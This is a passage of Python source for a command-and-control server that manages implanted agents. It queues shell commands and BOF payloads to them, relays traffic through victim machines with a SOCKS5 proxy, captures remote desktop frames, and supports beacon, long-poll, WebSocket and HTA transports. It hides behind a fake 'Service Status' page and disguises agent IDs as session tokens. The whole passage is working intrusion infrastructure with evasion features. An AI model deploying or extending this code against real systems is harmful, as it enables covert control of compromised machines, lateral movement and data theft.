                self._cleanup_agent_socks(agent)
                del self.agents[agent_id]
                self.events.emit({"event": "agent_killed", "agent_id": agent_id})

            return web.Response(text=encrypted_response, content_type='text/html')
        else:
            metadata = data.get('metadata') or {'mode': 'beacon'}
            metadata['ip'] = request.remote or 'Unknown'
            transport_type = 'https' if request.secure else 'http'
            agent = self.register_agent_common(agent_id, metadata, transport_type)
            agent.encryption_key = key_used
            self.events.emit({"event": "agent_registered", "agent": agent.get_info()})
            logger.info(f"Rejoined agent {agent_id}")
            return await self._http_do_checkin(request, data, key_used)

    async def _http_do_results(self, request, data, key_used):
        """Process command results from parsed data"""
        agent_id = data.get('agent_id')
        if not agent_id or agent_id not in self.agents:
            return web.Response(status=404)
        agent = self.agents[agent_id]
        agent.last_seen = datetime.now()
        output = data.get('output', '')
        command = data.get('command', '')
        command_id = data.get('command_id', '')
        timestamp = data.get('timestamp', '')
        if self._resolve_pending(agent, command_id, output):
            pass
        elif agent.mode == 'beacon':
            agent.pending_results.append({
                'command': command, 'output': output,
                'timestamp': timestamp, 'received_at': datetime.now().isoformat()
            })
        else:
            try:
                agent.response_queue.put_nowait(output)
            except asyncio.QueueFull:
                pass
        if command:
            self.events.emit({
                "event": "agent_result",
                "agent_id": agent_id,
                "command": command,
                "output": output[:500],
            })
        response = {'type': 'result_ack', 'status': 'success'}
        encrypted_response = self.simple_encrypt(json.dumps(response), key_used)
        return web.Response(text=encrypted_response, content_type='text/html')

    async def _http_handle_index(self, request: 'web.Request') -> 'web.Response':
        """Serve a fake page for browser visitors"""
        html = """<!DOCTYPE html>
<html><head><title>Service Status</title></head>
<body><h1>Service is running</h1><p>All systems operational.</p></body></html>"""
        return web.Response(text=html, content_type='text/html')

    async def _http_handle_register(self, request: 'web.Request') -> 'web.Response':
        """Handle agent registration via HTTP POST"""
        try:
            body = await request.text()
            decrypted, key_used = self.try_decrypt(body)
            data = json.loads(decrypted)

            msg_type = data.get('type')
            if msg_type != 'register':
                return web.Response(status=400)

            agent_id = str(uuid.uuid4())[:8]
            metadata = data.get('metadata', {})

            # Get client IP
            peername = request.remote
            metadata['ip'] = peername or 'Unknown'

            # Determine transport type from request scheme
            transport_type = 'https' if request.secure else 'http'

            agent = self.register_agent_common(agent_id, metadata, transport_type)
            agent.encryption_key = key_used  # Store per-agent key

            response = {
                'type': 'registered',
                'agent_id': agent_id,
                'status': 'success'
            }
            encrypted_response = self.simple_encrypt(json.dumps(response), key_used)
            return web.Response(text=encrypted_response, content_type='text/html')

        except Exception as e:
            logger.error(f"HTTP register error: {e}")
            return web.Response(status=500)

    async def _http_handle_checkin(self, request: 'web.Request') -> 'web.Response':
        """Handle agent checkin/poll via HTTP POST (beacon or long-poll)"""
        try:
            body = await request.text()
            decrypted, key_used = self.try_decrypt(body)
            data = json.loads(decrypted)

            msg_type = data.get('type')
            agent_id = data.get('agent_id')

            if msg_type == 'checkin' and agent_id:
                if agent_id in self.agents:
                    agent = self.agents[agent_id]
                    agent.last_seen = datetime.now()

                    # Update transport type if changed
                    transport_type = 'https' if request.secure else 'http'
                    agent.transport_type = transport_type

                    # Update metadata if provided
                    metadata = data.get('metadata', {})
                    if metadata:
                        if not agent._mode_set_by_operator:
                            agent.mode = metadata.get('mode', agent.mode)
                        if not agent._interval_set_by_operator:
                            agent.beacon_interval = metadata.get('beacon_interval', agent.beacon_interval)
                            agent.beacon_jitter = metadata.get('beacon_jitter', agent.beacon_jitter)

                    # Process any results sent with the checkin
                    results = data.get('results', [])
                    for result in results:
                        output = result.get('output', '')
                        command = result.get('command', '')
                        timestamp = result.get('timestamp', '')

                        if agent.mode == 'beacon':
                            agent.pending_results.append({
                                'command': command,
                                'output': output,
                                'timestamp': timestamp,
                                'received_at': datetime.now().isoformat()
                            })
                        else:
                            try:
                                agent.response_queue.put_nowait(output)
                            except asyncio.QueueFull:
                                pass

                    # Collect commands to send back
                    commands = []

                    if agent.mode == 'beacon':
                        # Beacon mode: drain all queued commands immediately
                        while not agent.command_queue.empty():
                            try:
                                cmd = agent.command_queue.get_nowait()
                                if isinstance(cmd, dict):
                                    cmd = cmd.get('command', '')
                                commands.append({
                                    'type': 'command',
                                    'command': cmd,
                                    'timestamp': datetime.now().isoformat()
                                })
                                logger.debug(f"HTTP command sent to {agent_id}: {cmd}")
                            except asyncio.QueueEmpty:
                                break
                    else:
                        # Long-poll mode: wait up to 30s for a command
                        try:
                            cmd = await asyncio.wait_for(agent.command_queue.get(), timeout=30.0)
                            commands.append({
                                'type': 'command',
                                'command': cmd,
                                'timestamp': datetime.now().isoformat()
                            })
                            logger.debug(f"HTTP long-poll command sent to {agent_id}: {cmd}")
                        except asyncio.TimeoutError:
                            pass  # No commands, return empty

                    if commands:
                        response = {
                            'type': 'commands',
                            'commands': commands
                        }
                    else:
                        response = {
                            'type': 'no_commands'
                        }

                    encrypted_response = self.simple_encrypt(json.dumps(response), key_used)
                    return web.Response(text=encrypted_response, content_type='text/html')

                else:
                    # Unknown agent_id — re-register
                    new_id = str(uuid.uuid4())[:8]
                    metadata = data.get('metadata', {})
                    peername = request.remote
                    metadata['ip'] = peername or 'Unknown'
                    transport_type = 'https' if request.secure else 'http'
                    agent = self.register_agent_common(new_id, metadata, transport_type)
                    agent.encryption_key = key_used

                    response = {
                        'type': 'registered',
                        'agent_id': new_id,
                        'status': 'success'
                    }
                    encrypted_response = self.simple_encrypt(json.dumps(response), key_used)
                    return web.Response(text=encrypted_response, content_type='text/html')

            return web.Response(status=400)

        except Exception as e:
            logger.error(f"HTTP checkin error: {e}")
            return web.Response(status=500)

    async def _http_handle_results(self, request: 'web.Request') -> 'web.Response':
        """Handle command results via HTTP POST"""
        try:
            body = await request.text()
            decrypted, key_used = self.try_decrypt(body)
            data = json.loads(decrypted)

            agent_id = data.get('agent_id')
            if not agent_id or agent_id not in self.agents:
                return web.Response(status=404)

            agent = self.agents[agent_id]
            agent.last_seen = datetime.now()

            output = data.get('output', '')
            command = data.get('command', '')
            timestamp = data.get('timestamp', '')

            if agent.mode == 'beacon':
                agent.pending_results.append({
                    'command': command,
                    'output': output,
                    'timestamp': timestamp,
                    'received_at': datetime.now().isoformat()
                })
            else:
                try:
                    agent.response_queue.put_nowait(output)
                except asyncio.QueueFull:
                    pass

            logger.debug(f"HTTP result received from {agent_id}: {command[:50]}...")

            response = {'type': 'result_ack', 'status': 'success'}
            encrypted_response = self.simple_encrypt(json.dumps(response), key_used)
            return web.Response(text=encrypted_response, content_type='text/html')

        except Exception as e:
            logger.error(f"HTTP results error: {e}")
            return web.Response(status=500)

    async def _http_handle_heartbeat(self, request: 'web.Request') -> 'web.Response':
        """Handle heartbeat via HTTP GET"""
        # Check for agent_id in query params (disguised as session token)
        agent_id = request.query.get('sid', '')

        if agent_id and agent_id in self.agents:
            self.agents[agent_id].last_seen = datetime.now()

        response = {'type': 'heartbeat_ack', 'status': 'alive'}
        body = json.dumps(response)
        encrypted_response = self.encrypt_for_agent(agent_id, body) if agent_id else self.simple_encrypt(body)
        return web.Response(text=encrypted_response, content_type='text/html')

    # ──────────────────────────────────────────────
    # Command dispatch (transport-agnostic)
    # ──────────────────────────────────────────────

    async def send_command_to_agent(self, agent_id: str, command: str) -> str:
        """Queue command for agent and wait for response"""
        if agent_id not in self.agents:
            return "Agent not found"

        agent = self.agents[agent_id]
        command_id = str(uuid.uuid4())[:8]

        agent.command_history.append({
            'command': command,
            'command_id': command_id,
            'queued_at': datetime.now().isoformat()
        })

        cmd_msg = {
            'type': 'command',
            'command': command,
            'command_id': command_id,
            'timestamp': datetime.now().isoformat()
        }

        event_type = "command_queued" if agent.mode in ("beacon", "http_poll") else "command_sent"
        self.events.emit({
            "event": event_type,
            "agent_id": agent_id,
            "command": command,
            "operator": "cli",
        })

        # HTA agents: thread-safe command delivery
        if agent.mode == 'http_poll':
            with agent._cmd_lock:
                agent.http_pending_commands.append(cmd_msg)
            transport_note = f" via {agent.transport_type.upper()}" if agent.is_http() else ""
            return f"[*] Command queued for beacon{transport_note} (will execute on next checkin)"

        # Beacon mode: queue and return immediately
        if agent.mode == 'beacon':
            await agent.command_queue.put(cmd_msg)
            transport_note = f" via {agent.transport_type.upper()}" if agent.is_http() else ""
            return f"[*] Command queued for beacon{transport_note} (will execute on next checkin in ~{agent.beacon_interval}s)"

        # Streaming mode: use future for command-response correlation
        future = asyncio.get_event_loop().create_future()
        agent.pending_commands[command_id] = future
        await agent.command_queue.put(cmd_msg)

        if not agent.is_http() and agent.websocket not in self.active_connections:
            agent.pending_commands.pop(command_id, None)
            return "Agent is not connected"

        timeout = 60.0 if agent.is_http() else 45.0
        try:
            response = await asyncio.wait_for(future, timeout=timeout)
            return response
        except asyncio.TimeoutError:
            agent.pending_commands.pop(command_id, None)
            return "Command timeout - no response from agent"

    def _resolve_pending(self, agent, command_id: str, output: str) -> bool:
        """Complete a streaming waiter. A missing command_id matches only when one waiter is outstanding."""
        if command_id and command_id in agent.pending_commands:
            future = agent.pending_commands.pop(command_id)
            if not future.done():
                future.set_result(output)
            return True
        if getattr(agent, 'mode', '') == 'beacon':
            return False
        waiting = [(cid, fut) for cid, fut in agent.pending_commands.items() if not fut.done()]
        if len(waiting) != 1:
            return False
        cid, future = waiting[0]
        future.set_result(output)
        agent.pending_commands.pop(cid, None)
        return True

    async def send_bof_to_agent(self, agent_id: str, bof_data: str, bof_args='', entry: str = 'go') -> str:
        """Send a BOF. Args may be packed bytes, a CLI arg list, or a raw arg string. Encoded once."""
        import base64
        if isinstance(bof_args, (bytes, bytearray)):
            raw = bytes(bof_args)
        elif isinstance(bof_args, (list, tuple)):
            from evasion.bof_packer import parse_bof_args
            raw = parse_bof_args(list(bof_args))
        elif bof_args:
            from evasion.bof_packer import parse_bof_args
            raw = parse_bof_args(str(bof_args).split())
        else:
            raw = b''
        args_b64 = base64.b64encode(raw).decode() if raw else ''
        command = f"__bof:{entry}:{args_b64}:{bof_data}"
        return await self.send_command_to_agent(agent_id, command)

    def get_agent_list(self) -> list:
        """Get list of all agents"""
        return [agent.get_info() for agent in self.agents.values()]

    def get_active_agents(self) -> list:
        """Get list of active agents"""
        active = []
        for agent in self.agents.values():
            if agent.is_http():
                # HTTP agent is active if seen recently
                if agent.mode == 'beacon':
                    max_interval = agent.beacon_interval * 2 + 60
                else:
                    max_interval = 90  # Long-poll timeout + buffer
                time_since = (datetime.now() - agent.last_seen).total_seconds()
                if time_since < max_interval:
                    active.append(agent.get_info())
            else:
                if agent.websocket in self.active_connections:
                    active.append(agent.get_info())
        return active

    def get_agent_results(self, agent_id: str, clear: bool = False) -> list:
        """Get pending results from agent"""
        if agent_id not in self.agents:
            return []

        agent = self.agents[agent_id]
        results = agent.pending_results.copy()

        self._note_desktop(agent)
        if clear:
            agent.pending_results.clear()

        return results

    def _note_desktop(self, agent):
        for row in agent.pending_results:
            cmd = str(row.get('command') or '')
            out = row.get('output') or ''
            if not cmd.startswith('__hd:'):
                continue
            if out.startswith('HDIMG:') and out != 'HDIMG:same':
                agent.desktop_frame = out
            elif out and not out.startswith('HDIMG:'):
                agent.desktop_status = out[:240]

    def get_desktop_view(self, agent_id: str) -> dict:
        agent = self.agents.get(agent_id)
        if not agent:
            return {}
        self._note_desktop(agent)
        frame = getattr(agent, 'desktop_frame', '')
        if frame == 'HDIMG:same':
            frame = ''
        return {
            'frame': frame,
            'status': getattr(agent, 'desktop_status', ''),
        }

    def check_agent_health(self, agent_id: str) -> str:
        """Check if beacon agent might be dead; clean up SOCKS if so"""
        if agent_id not in self.agents:
            return ""

        agent = self.agents[agent_id]

        # Only check beacons
        if agent.mode != 'beacon':
            return ""

        # Calculate max expected time between checkins
        beacon_interval = agent.beacon_interval
        beacon_jitter_percent = agent.beacon_jitter

        # Max interval = base + jitter + 3 minute grace period
        jitter_seconds = beacon_interval * (beacon_jitter_percent / 100.0)
        max_expected_interval = beacon_interval + jitter_seconds + 180  # 3 minutes grace

        # Check time since last seen
        time_since_last_seen = (datetime.now() - agent.last_seen).total_seconds()

        if time_since_last_seen > max_expected_interval:
            if getattr(agent, 'socks_server_obj', None):
                self._cleanup_agent_socks(agent)
                logger.info(f"Cleaned up orphaned SOCKS proxy for dead agent {agent_id}")
            return f"Agent {agent_id} may be dead (last seen {int(time_since_last_seen/60)} minutes ago, expected checkin every {beacon_interval}s)"

        return ""

    async def set_beacon_interval(self, agent_id: str, interval: int, jitter: int = None) -> str:
        """Set beacon sleep interval for agent"""
        if agent_id not in self.agents:
            return "Agent not found"

        agent = self.agents[agent_id]
        agent.beacon_interval = interval
        if jitter is not None:
            agent.beacon_jitter = jitter
        agent._interval_set_by_operator = True

        if agent.is_http():
            # For HTTP agents, queue a set_interval command for next poll
            await agent.command_queue.put(f"__set_interval:{interval}")
            return f"Beacon interval command queued (will apply on next checkin)"

        message = {
            'type': 'set_interval',
            'interval': interval
        }
        encrypted = self.simple_encrypt(json.dumps(message), agent.encryption_key)

        # For beacon mode, wait for agent to check in
        max_retries = 60 if agent.mode == 'beacon' else 1
        for attempt in range(max_retries):
            try:
                if agent.websocket in self.active_connections:
                    await agent.websocket.send(encrypted)
                    logger.info(f"Set beacon interval for {agent_id} to {interval}s")
                    return f"Beacon interval set to {interval} seconds"
                else:
                    if attempt < max_retries - 1:
                        await asyncio.sleep(1)
                    else:
                        return f"Timeout - beacon didn't check in within {max_retries} seconds"
            except websockets.exceptions.ConnectionClosed:
                if attempt < max_retries - 1:
                    await asyncio.sleep(1)
                else:
                    return "Failed - connection closed"

        return "Failed to set beacon interval"

    async def upgrade_to_streaming(self, agent_id: str) -> str:
        """Upgrade agent from beacon to streaming mode"""
        if agent_id not in self.agents:
            return "Agent not found"

        agent = self.agents[agent_id]

        if agent.mode == 'streaming':
            return "Agent is already in streaming mode"

        if agent.is_http():
            # For HTTP agents, upgrade means switching to long-poll mode
            agent.mode = 'streaming'
            agent._mode_set_by_operator = True
            logger.info(f"Agent {agent_id} upgraded to streaming/long-poll mode via {agent.transport_type.upper()}")
            return f"Agent upgraded to streaming mode (HTTP long-poll)"

        if not self.streaming_module:
            return "Error: Streaming module not available"

        # WebSocket: send upgrade command with streaming module
        message = {
            'type': 'upgrade_mode',
            'mode': 'streaming',
            'module_code': self.streaming_module
        }
        encrypted = self.simple_encrypt(json.dumps(message), agent.encryption_key)

        max_retries = 60 if agent.mode == 'beacon' else 1
        for attempt in range(max_retries):
            try:
                if agent.websocket in self.active_connections:
                    await agent.websocket.send(encrypted)
                    agent.mode = 'streaming'
                    logger.info(f"Agent {agent_id} upgraded to streaming mode (staged module: {len(self.streaming_module)} bytes)")
                    return f"Agent upgraded to streaming mode (loaded {len(self.streaming_module)} byte module)"
                else:
                    if attempt < max_retries - 1:
                        await asyncio.sleep(1)
                    else:
                        return f"Upgrade timeout - beacon didn't check in within {max_retries} seconds"
            except websockets.exceptions.ConnectionClosed:
                if attempt < max_retries - 1:
                    await asyncio.sleep(1)
                else:
                    return "Upgrade failed - connection closed"

        return "Upgrade failed"

    def _callback_host(self, host: str) -> str:
        if host in ("0.0.0.0", "::", ""):
            return "127.0.0.1"
        return host

    async def upgrade_to_websocket(self, agent_id: str, ws_host: str = None, ws_port: int = None) -> str:
        """Upgrade HTTP agent to WebSocket transport"""
        if agent_id not in self.agents:
            return "Agent not found"

        agent = self.agents[agent_id]

        if not agent.is_http():
            return "Agent is already using WebSocket transport"

        # Find the WebSocket listener to get its host/port
        if ws_host is None or ws_port is None:
            for name, info in self.listeners.items():
                if info['type'] == 'websocket':
                    ws_host = info['host']
                    ws_port = info['port']
                    break

        if ws_host is None or ws_port is None:
            return "No WebSocket listener running. Start one first with 'start [host] [port]'"
        ws_host = self._callback_host(ws_host)

        # Queue upgrade command for the HTTP agent
        upgrade_cmd = json.dumps({
            'type': 'upgrade_websocket',
            'ws_host': ws_host,
            'ws_port': ws_port
        })
        await agent.command_queue.put(f"__upgrade_ws:{upgrade_cmd}")
        return f"WebSocket upgrade command queued (agent will connect to ws://{ws_host}:{ws_port})"

    async def downgrade_to_beacon(self, agent_id: str, interval: int = 60) -> str:
        """Downgrade agent from streaming to beacon mode"""
        if agent_id not in self.agents:
            return "Agent not found"

        agent = self.agents[agent_id]

        if agent.mode == 'beacon':
            return "Agent is already in beacon mode"

        if agent.is_http():
            agent.mode = 'beacon'
            agent.beacon_interval = interval
            # Keep the operator choice. False lets the next checkin metadata
            # flip the agent straight back to streaming.
            agent._mode_set_by_operator = True
            agent._interval_set_by_operator = True
            await agent.command_queue.put(f"__set_interval:{interval}")
            logger.info(f"Agent {agent_id} downgraded to beacon mode ({interval}s) via {agent.transport_type.upper()}")
            return f"Agent downgraded to beacon mode ({interval}s interval)"

        if agent.websocket not in self.active_connections:
            return "Agent not connected (cannot downgrade)"

        message = {
            'type': 'downgrade_mode',
            'mode': 'beacon',
            'interval': interval
        }
        encrypted = self.simple_encrypt(json.dumps(message), agent.encryption_key)

        try:
            await agent.websocket.send(encrypted)
            agent.mode = 'beacon'
            agent.beacon_interval = interval
            logger.info(f"Agent {agent_id} downgraded to beacon mode ({interval}s)")
            return f"Agent downgraded to beacon mode ({interval}s interval)"
        except websockets.exceptions.ConnectionClosed:
            return "Downgrade failed - connection closed"

    def _cleanup_agent_socks(self, agent):
        """Tear down SOCKS proxy resources for an agent."""
        if getattr(agent, 'socks_task', None):
            agent.socks_task.cancel()
            agent.socks_task = None
        if getattr(agent, 'socks_server_obj', None):
            agent.socks_server_obj.close()
            agent.socks_server_obj = None
            agent.socks_proxy = None
        for q in getattr(agent, 'socks_data_queues', {}).values():
            try:
                q.put_nowait(None)
            except asyncio.QueueFull:
                pass

    async def kill_agent(self, agent_id: str) -> str:
        """Send kill command to terminate agent"""
        if agent_id not in self.agents:
            return "Agent not found"

        agent = self.agents[agent_id]

        if agent.is_http() or agent.transport_type in ('dns', 'smb'):
            await agent.command_queue.put("__kill")
            agent.pending_kill = True
            return f"Agent {agent_id} kill command queued (will terminate on next checkin)"

        message = {
            'type': 'kill',
            'command': 'terminate'
        }
        encrypted = self.simple_encrypt(json.dumps(message), agent.encryption_key)

        max_retries = 60 if agent.mode == 'beacon' else 1
        for attempt in range(max_retries):
            try:
                if agent.websocket in self.active_connections:
                    await agent.websocket.send(encrypted)
                    logger.info(f"Kill command sent to {agent_id}")

                    if agent.websocket in self.active_connections:
                        self.active_connections.discard(agent.websocket)
                    self._cleanup_agent_socks(agent)
                    del self.agents[agent_id]
                    self.events.emit({
                        "event": "agent_killed",
                        "agent_id": agent_id,
                    })

                    return f"Agent {agent_id} killed successfully"
                else:
                    if attempt < max_retries - 1:
                        await asyncio.sleep(1)
                    else:
                        if agent_id in self.agents:
                            self._cleanup_agent_socks(agent)
                            del self.agents[agent_id]
                        return f"Kill timeout - agent didn't check in (removed from tracking)"
            except websockets.exceptions.ConnectionClosed:
                if attempt < max_retries - 1:
                    await asyncio.sleep(1)
                else:
                    if agent_id in self.agents:
                        self._cleanup_agent_socks(agent)
                        del self.agents[agent_id]
                    return f"Agent connection closed (removed from tracking)"

        return "Failed to kill agent"

    async def _send_socks_to_agent(self, agent: 'Agent', message: dict):
        """Send a SOCKS message to an agent via its transport (WS or HTTP beacon)"""
        if agent.is_http():
            if not hasattr(agent, 'socks_pending_commands'):
                agent.socks_pending_commands = asyncio.Queue()
            await agent.socks_pending_commands.put(message)
        else:
            encrypted = self.simple_encrypt(json.dumps(message), agent.encryption_key)
            await agent.websocket.send(encrypted)

    async def start_socks_proxy(self, agent_id: str, local_port: int, socks_user: str = None, socks_pass: str = None) -> str:
        """Start SOCKS5 proxy through agent (WebSocket or HTTP beacon)"""
        if agent_id not in self.agents:
            return "Agent not found"

        agent = self.agents[agent_id]

        if not agent.is_http() and agent.websocket not in self.active_connections:
            return "Agent not connected"

        if agent.socks_proxy is not None:
            return f"SOCKS proxy already running on port {agent.socks_proxy}"

        try:
            agent.socks_proxy = local_port
            agent.socks_user = socks_user
            agent.socks_pass = socks_pass
            if not hasattr(agent, 'socks_pending_commands'):
                agent.socks_pending_commands = asyncio.Queue()
            agent.socks_task = asyncio.create_task(self._run_socks_server(agent_id, local_port))
            done, _pending = await asyncio.wait({agent.socks_task}, timeout=0.5)
            if agent.socks_task.done():
                exc = agent.socks_task.exception()
                agent.socks_proxy = None
                agent.socks_task = None
                return f"Failed to start SOCKS proxy: {exc}"

            message = {
                'type': 'socks_init',
                'port': local_port
            }
            if agent.is_http():
                await agent.socks_pending_commands.put(message)
            else:
                encrypted = self.simple_encrypt(json.dumps(message), agent.encryption_key)
                await agent.websocket.send(encrypted)

            transport_note = " (beacon — latency ≈ beacon interval)" if agent.is_http() else ""
            logger.info(f"SOCKS proxy started for {agent_id} on port {local_port}{transport_note}")
            return f"SOCKS proxy started on 127.0.0.1:{local_port}{transport_note}"

        except Exception as e:
            agent.socks_proxy = None
            return f"Failed to start SOCKS proxy: {str(e)}"

    async def stop_socks_proxy(self, agent_id: str) -> str:
        """Stop SOCKS5 proxy for an agent."""
        if agent_id not in self.agents:
            return "Agent not found"
        agent = self.agents[agent_id]
        if agent.socks_proxy is None:
            return "No SOCKS proxy running for this agent"
        port = agent.socks_proxy
        self._cleanup_agent_socks(agent)
        logger.info(f"SOCKS proxy stopped for {agent_id} (was on port {port})")
        return f"SOCKS proxy stopped (was on port {port})"

    async def _run_socks_server(self, agent_id: str, port: int):
        """Run SOCKS5 server"""
        server = await asyncio.start_server(
            lambda r, w: self._handle_socks_client(agent_id, r, w),
            '127.0.0.1', port
        )
        agent = self.agents.get(agent_id)
        if agent:
            agent.socks_server_obj = server
        logger.info(f"SOCKS server listening on 127.0.0.1:{port}")
        async with server:
            await server.serve_forever()

    async def _handle_socks_client(self, agent_id: str, reader, writer):
        """Handle SOCKS5 client connection"""
        conn_id = str(uuid.uuid4())[:8]
        try:
            agent = self.agents.get(agent_id)
            if not agent:
                writer.close()
                await writer.wait_closed()
                return
            if not agent.is_http() and agent.websocket not in self.active_connections:
                writer.close()
                await writer.wait_closed()
                return

            agent.socks_data_queues[conn_id] = asyncio.Queue()

            # SOCKS5 handshake
            data = await reader.read(262)
            if len(data) < 2 or data[0] != 0x05:
                writer.close()
                await writer.wait_closed()
                return

            if agent.socks_user and agent.socks_pass:
                # Require username/password auth (RFC 1929)
                methods = data[2:2+data[1]]
                if 0x02 not in methods:
                    writer.write(b'\x05\xFF')
                    await writer.drain()
                    writer.close()
                    await writer.wait_closed()
                    return
                writer.write(b'\x05\x02')
                await writer.drain()
                auth_data = await reader.read(513)
                if len(auth_data) < 3 or auth_data[0] != 0x01:
                    writer.write(b'\x01\x01')
                    await writer.drain()
                    writer.close()
                    await writer.wait_closed()
                    return
                ulen = auth_data[1]
                uname = auth_data[2:2+ulen].decode('utf-8', errors='replace')
                plen = auth_data[2+ulen]
                passwd = auth_data[3+ulen:3+ulen+plen].decode('utf-8', errors='replace')
                if uname != agent.socks_user or passwd != agent.socks_pass:
                    writer.write(b'\x01\x01')
                    await writer.drain()
                    writer.close()
                    await writer.wait_closed()
                    return
                writer.write(b'\x01\x00')
                await writer.drain()
            else:
                writer.write(b'\x05\x00')
                await writer.drain()

            # Get request
            data = await reader.read(4)
            if len(data) != 4:
                writer.close()
                await writer.wait_closed()
                return

            cmd, atyp = data[1], data[3]

            if cmd != 0x01:
                writer.write(b'\x05\x07\x00\x01' + b'\x00' * 6)
                await writer.drain()
                writer.close()
                await writer.wait_closed()
                return

            if atyp == 0x01:  # IPv4
                addr_data = await reader.read(6)
                addr = socket.inet_ntoa(addr_data[:4])
                port = struct.unpack('>H', addr_data[4:])[0]
            elif atyp == 0x03:  # Domain
                addr_len = (await reader.read(1))[0]
                addr_data = await reader.read(addr_len + 2)
                addr = addr_data[:addr_len].decode()
                port = struct.unpack('>H', addr_data[addr_len:])[0]
            elif atyp == 0x04:  # IPv6
                addr_data = await reader.read(18)
                addr = socket.inet_ntop(socket.AF_INET6, addr_data[:16])
                port = struct.unpack('>H', addr_data[16:])[0]
            else:
                writer.write(b'\x05\x08\x00\x01' + b'\x00' * 6)
                await writer.drain()
                writer.close()
                await writer.wait_closed()
                return

            conn_msg = {
                'type': 'socks_connect',
                'host': addr,
                'port': port,
                'conn_id': conn_id
            }
            await self._send_socks_to_agent(agent, conn_msg)

            ack_timeout = 30.0 if agent.is_http() else 15.0
            try:
                ack = await asyncio.wait_for(agent.socks_data_queues[conn_id].get(), timeout=ack_timeout)
                if isinstance(ack, dict) and ack.get('type') == 'connect_ack':
                    if not ack.get('success'):
                        writer.write(b'\x05\x05\x00\x01' + b'\x00' * 6)
                        await writer.drain()
                        writer.close()
                        await writer.wait_closed()
                        return
            except asyncio.TimeoutError:
                writer.write(b'\x05\x04\x00\x01' + b'\x00' * 6)
                await writer.drain()
                writer.close()
                await writer.wait_closed()
                return

            writer.write(b'\x05\x00\x00\x01' + b'\x00' * 6)
            await writer.drain()

            task1 = asyncio.create_task(self._relay_socks_to_agent(agent, reader, conn_id))
            task2 = asyncio.create_task(self._relay_agent_to_socks(agent, writer, conn_id))
            try:
                done, pending = await asyncio.wait([task1, task2], return_when=asyncio.FIRST_COMPLETED)
                for t in pending:
                    t.cancel()
            except Exception:
                task1.cancel()
                task2.cancel()

        except Exception as e:
            logger.error(f"SOCKS client error: {e}")
        finally:
            if agent_id in self.agents:
                self.agents[agent_id].socks_data_queues.pop(conn_id, None)
            writer.close()
            await writer.wait_closed()

    async def _relay_socks_to_agent(self, agent: Agent, reader, conn_id: str):
        """Relay data from SOCKS client to agent"""
        try:
            while True:
                data = await reader.read(4096)
                if not data:
                    logger.info(f"SOCKS relay->agent: client disconnected conn_id={conn_id}")
                    break
                logger.info(f"SOCKS relay->agent: {len(data)} bytes conn_id={conn_id}")
                msg = {
                    'type': 'socks_send',
                    'conn_id': conn_id,
                    'data': base64.b64encode(data).decode()
                }
                await self._send_socks_to_agent(agent, msg)
        except Exception as e:
            logger.error(f"Relay to agent error: {e}")

    async def _relay_agent_to_socks(self, agent: Agent, writer, conn_id: str):
        """Relay data from agent to SOCKS client"""
        try:
            q = agent.socks_data_queues.get(conn_id)
            if not q:
                logger.warning(f"SOCKS relay<-agent: no queue for conn_id={conn_id}")
                return
            logger.info(f"SOCKS relay<-agent: waiting for data conn_id={conn_id}")
            while True:
                data = await q.get()
                if data is None:
                    logger.info(f"SOCKS relay<-agent: got None (close) conn_id={conn_id}")
                    break
                if isinstance(data, str):
                    decoded = base64.b64decode(data)
                    logger.info(f"SOCKS relay<-agent: writing {len(decoded)} bytes conn_id={conn_id}")
                    writer.write(decoded)
                else:
                    logger.info(f"SOCKS relay<-agent: writing {len(data)} raw bytes conn_id={conn_id}")
                    writer.write(data)
                await writer.drain()
        except Exception as e:
            logger.error(f"Relay to SOCKS error: {e}")

    def _make_hta_handler(self):
        """Create HTTP request handler class for HTA polling agents"""
        server_ref = self

        class HTAHandler(BaseHTTPRequestHandler):
            def log_message(self, format, *args):
                pass  # Suppress default HTTP logging

            def _is_valid_path(self, path):
                """Check if request path matches HTA endpoint or profile URIs"""
                if path == '/hta':
                    return True
                if server_ref.profile:
                    all_uris = server_ref.profile.http_post.uris + server_ref.profile.http_get.uris
                    return path in all_uris
                return False

            def _decode_body(self, body, agent_key=None):
                """Decode request body, reversing profile transforms if active"""
                if server_ref.profile:
                    raw_bytes = ProfileTransformer.decode(body, server_ref.profile.http_post.body)
                    b64_data = base64.b64encode(raw_bytes).decode()
                else:
                    b64_data = body
                if agent_key:
                    return server_ref.simple_decrypt(b64_data, agent_key)
                result, _ = server_ref.try_decrypt(b64_data)
                return result

            def _encode_response(self, encrypted_str):
                """Encode response, applying profile transforms if active"""
                if server_ref.profile:
                    raw_bytes = base64.b64decode(encrypted_str)
                    return ProfileTransformer.encode(raw_bytes, server_ref.profile.http_get.body).encode()
                return encrypted_str.encode()

            def _send_profile_headers(self):
                """Set response headers based on active profile"""
                if server_ref.profile and 'Content-Type' in server_ref.profile.http_get.headers:
                    self.send_header('Content-Type', server_ref.profile.http_get.headers['Content-Type'])
                else:
                    self.send_header('Content-Type', 'text/plain')

            def do_POST(self):
                if not self._is_valid_path(self.path):
                    self.send_error(404)
                    return

                content_length = int(self.headers.get('Content-Length', 0))
                body = self.rfile.read(content_length).decode('utf-8', errors='replace')

                try:
                    decrypted = self._decode_body(body)
                    data = json.loads(decrypted)
                    msg_type = data.get('type')

                    if msg_type == 'register':
                        agent_id = str(uuid.uuid4())[:8]
                        metadata = data.get('metadata', {})
                        metadata['ip'] = self.client_address[0]
                        agent = server_ref.register_agent_common(agent_id, metadata, 'hta')
                        agent.mode = 'http_poll'
                        agent.c2s_key, agent.s2c_key = server_ref.derive_agent_keys(agent_id)
                        server_ref.events.emit({
                            "event": "agent_registered",
                            "agent": agent.get_info(),
                        })

                        response = {'type': 'registered', 'agent_id': agent_id, 'status': 'success'}
                        encrypted = server_ref.simple_encrypt(json.dumps(response), agent.encryption_key)
                        self.send_response(200)
                        self._send_profile_headers()
                        self.end_headers()
                        self.wfile.write(self._encode_response(encrypted))

                    elif msg_type == 'checkin':
                        agent_id = data.get('agent_id', '')
                        agent_key = None
                        if agent_id in server_ref.agents:
                            agent = server_ref.agents[agent_id]
                            agent.last_seen = datetime.now()
                            agent_key = agent.encryption_key

                            with agent._cmd_lock:
                                if agent.http_pending_commands:
                                    cmd_msg = agent.http_pending_commands.pop(0)
                                    response = cmd_msg if isinstance(cmd_msg, dict) else {'type': 'command', 'command': cmd_msg, 'timestamp': datetime.now().isoformat()}
                                else:
                                    response = {'type': 'checkin_ack', 'agent_id': agent_id, 'status': 'success'}
                        else:
                            response = {'type': 'error', 'message': 'Unknown agent'}

                        encrypted = server_ref.simple_encrypt(json.dumps(response), agent_key)
                        self.send_response(200)
                        self._send_profile_headers()
